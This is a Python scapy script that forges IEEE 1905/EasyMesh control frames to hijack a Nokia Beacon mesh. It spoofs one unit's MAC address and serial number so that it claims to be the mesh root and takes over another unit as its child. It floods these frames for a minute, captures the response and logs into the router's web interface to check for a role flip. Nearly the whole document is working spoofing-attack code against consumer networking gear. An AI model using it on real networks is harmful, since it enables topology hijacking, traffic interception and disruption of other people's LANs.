"""195-identity root claim onto 193's LAN-side EasyMesh agent (18.1 segment, PC cabled there).
195 is out of the way (off) -> no real 195 conflicting claims anywhere. 193 is green RGW on br-lan.
Frames (src = 195's real MAC MAC_24, plus PC-MAC variants):
  F1 195's verbatim live br-lan topology claim (node :81 + radio :82 + 0d caps)
  F2 BSGS native root-claim in 193's 0b:00:1a dialect: 195's serial ALCLB2A55934 + 195's MAC TLV
  F3 topology: 195 as root listing 193 as child node (c0:01:00, 193 mac + caps)
  F4 autoconfig search + topology query warmers
Reaction tells: 193's 0b:00:1a claim now carrying 195 MAC/serial (RE-PARENT), 193 topology listing
195 as upstream (TOPO_NOTIF), APCFG_RESPONSE, 193 addressing PC. Then live 18.1 UI flip read."""
import os, sys, struct, time, datetime
os.environ.setdefault("ProgramFiles", r"C:\Program Files")
os.environ.setdefault("ProgramFiles(x86)", r"C:\Program Files (x86)")
os.environ["PATH"] = r"C:\Program Files\Npcap\W64;" + os.environ.get("PATH", "")
sys.path.insert(0, os.getcwd())
from scapy.all import conf, Ether, Raw, sendp, sniff
from scapy.utils import wrpcap

names = list(conf.ifaces)
guid = next((n for n in names if conf.ifaces[n].name == "Ethernet 4"), None)
iobj = conf.ifaces[guid]; tf = iobj.name
pcm = getattr(iobj, "mac", None) or "MAC_29"
def h2b(m): return bytes.fromhex(m.replace(":", ""))
MCAST = "MAC_03"
M193 = "MAC_17"; M195 = "MAC_24"; M195R = "MAC_25"
S195 = "ALCLB2A55934"
print("iface", tf, "| PC", pcm, "| claiming identity", M195, S195)

def m1(mtype, mid, fid, flags=0x80):
    return struct.pack(">BH H B B", 0, mtype, mid & 0xFFFF, fid, flags)

# 195's verbatim live br-lan claim (captured in pc195ref baseline): c0:01:00 node+caps
CAP195 = bytes.fromhex("0d0001000e00010080000201018100020100b300010200000000000000")
F1 = m1(0x0000, 0xD100, 1) + b"\xc0\x01\x00" + b"\x06" + h2b(M195) + CAP195 \
     + b"\x02\x00\x06" + h2b(M195R)
# 193's native BSGS 0b:00:1a structure, 195's serial+MAC (193's own frame as template):
# 0b001a e03005 01 0014 f74dc472 0101 | 0c <serial12> | 01010006 <4B mac>
B3 = bytes.fromhex("0b001ae03005010014f74dc4720101")
F2 = m1(0x0004, 0xD200, 1, 0xc0) + B3 + b"\x0c" + S195.encode() + b"\x01\x01\x00\x06" + h2b("e0:1f:2b:d1")
# topology: 195 root, 193 child
F3 = m1(0x0000, 0xD300, 1) + b"\xc0\x01\x00" + b"\x06" + h2b(M195) + CAP195 \
     + b"\xc0\x01\x00" + b"\x06" + h2b(M193) + CAP195
# warmers
CAP193 = CAP195  # same cap block observed on 193 frames
F4 = m1(0x0007, 0xD400, 0, 0xc0) + b"\xc0\x01\x00" + b"\x06" + h2b(M193) + CAP193
F5 = m1(0x0002, 0xD500, 0)  # TOPOLOGY_QUERY to 193
frames = [
    ("195-live",     h2b(M195), F1),
    ("bsgs-195root", h2b(M195), F2),
    ("195-topo193",  h2b(M195), F3),
    ("apcfg-search", h2b(M195), F4),
    ("topo-query",   h2b(M195), F5),
    ("bsgs-195root@PC", h2b(pcm), F2),
    ("live@PC",      h2b(pcm), F1),
]

print("\n== 10s baseline (193's 0b:00:1a claims must be present) ==")
pre = sniff(iface=tf, timeout=10, count=600)
c193v = 0
for p in pre:
    r = bytes(p)
    if len(r) > 16 and p[Ether].src.lower() == M193 and r[12:14].hex() == "893a":
        c193v += 1
        if c193v <= 2:
            print("  193 1905: " + " ".join("%02x" % x for x in r[14:14+48]))
if c193v == 0:
    print("!! no 193 1905 on this segment - wrong port. ABORT (no blind fire).")
    print("DONE"); sys.exit(0)
print("193 1905 frames in baseline:", c193v, "-> agent alive on this segment")

print("\n== fire 195-identity stream, 60s ==")
t_end = time.time() + 60; n = 0; i = 0
while time.time() < t_end:
    nm, src, p = frames[i % len(frames)]; i += 1
    sendp(Ether(src=src, dst=MCAST) / Raw(p), iface=tf, verbose=False); n += 1
    sendp(Ether(src=src, dst=M193) / Raw(p), iface=tf, verbose=False); n += 1
    time.sleep(0.12)
print("sent:", n)

ts = datetime.datetime.now().strftime("%H%M%S")
outf = os.path.join(os.getcwd(), "out", "pc193_195root_%s.pcap" % ts)
print("\n== 45s reaction capture ==")
pk = sniff(iface=tf, timeout=45, count=3000)
wrpcap(outf, pk)
MT = {0:"TOPO_DISC",1:"TOPO_NOTIF",2:"TOPO_QUERY",3:"TOPO_RESP",4:"VENDOR",5:"LMQ",6:"LMR",7:"APCFG_SRCH",8:"APCFG_RESP"}
c_reparent = c_apr = c_addrpc = 0
samples = []
for p in pk:
    r = bytes(p)
    if len(r) < 16 or r[12:14].hex() != "893a": continue
    src = p[Ether].src.lower(); dst = p[Ether].dst.lower()
    body = r[14:]; mt = struct.unpack(">H", body[1:3])[0]
    if src != M193: continue
    if h2b(M195) in body or S195.encode() in r:
        c_reparent += 1
    if mt == 8: c_apr += 1
    if dst == pcm.lower()[:12] or dst in (pcm,):
        c_addrpc += 1
    if c_reparent + c_apr > 0 and len(samples) < 10:
        samples.append((MT.get(mt, "0x%x" % mt), body[:48], " ".join("%02x" % x for x in body[:48])))
    elif len(samples) < 10 and mt in (0, 1, 4) and "0b001a" in body.hex():
        samples.append((MT.get(mt) + " BSGS", body[:48], " ".join("%02x" % x for x in body[:48])))
print("193 frames carrying 195 identity (RE-PARENT):", c_reparent)
print("193 APCFG_RESPONSE:", c_apr)
print("193 frames addressed to PC:", c_addrpc)
for tag, b, hx in samples:
    print("   193 %s: %s" % (tag, hx))
print("save:", outf)

print("\n== 18.1 UI live flip check ==")
from nokia_beacon2 import Beacon2
PASS = os.environ.get("NOKIA_PASS", "__NOKIA_UI_PASS__")
try:
    nn = Beacon2("192.168.18.1", "admin", PASS)
    if nn.login():
        wm = nn.get("whw_beacon_mode_app_status_web_app.cgi?getWorkMode").get("workMode")
        ms = nn.get("mesh_status_web_app.cgi")
        print("workMode:", wm, "| root_info:", ms.get("root_info"),
              "| rgw:", [s.get("SerialNumber") for s in (ms.get("is_rgwSerialNo") or [])],
              "| beacons:", ms.get("beacon_detail"))
    else:
        print("18.1 login failed (UI may have just gone dark = adopting)")
except Exception as ex:
    print("18.1 unreachable:", str(ex)[:60])
print("DONE")


